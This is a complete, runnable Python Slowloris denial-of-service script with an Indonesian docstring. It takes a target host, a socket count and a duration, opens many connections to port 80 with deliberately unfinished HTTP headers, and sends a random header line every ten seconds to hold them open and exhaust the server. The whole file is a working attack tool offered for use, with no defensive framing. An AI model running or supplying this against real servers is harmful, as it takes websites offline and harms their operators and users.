"""Slowloris kecil: tahan banyak koneksi HTTP dengan header yang tak pernah selesai.
python3 slowloris.py HOST SOCKETS SECONDS"""
import random
import socket
import sys
import time

host, n, dur = sys.argv[1], int(sys.argv[2]), float(sys.argv[3])


def opensock():
    s = socket.create_connection((host, 80), timeout=5)
    s.send(f"GET /?{random.randint(0, 99999)} HTTP/1.1\r\nHost: {host}\r\nUser-Agent: Mozilla/5.0\r\n".encode())
    return s


socks, end = [], time.time() + dur
while time.time() < end:
    while len(socks) < n:
        try:
            socks.append(opensock())
        except OSError:
            break
    for s in list(socks):
        try:
            s.send(f"X-a: {random.randint(1, 5000)}\r\n".encode())
        except OSError:
            socks.remove(s)
    time.sleep(10)
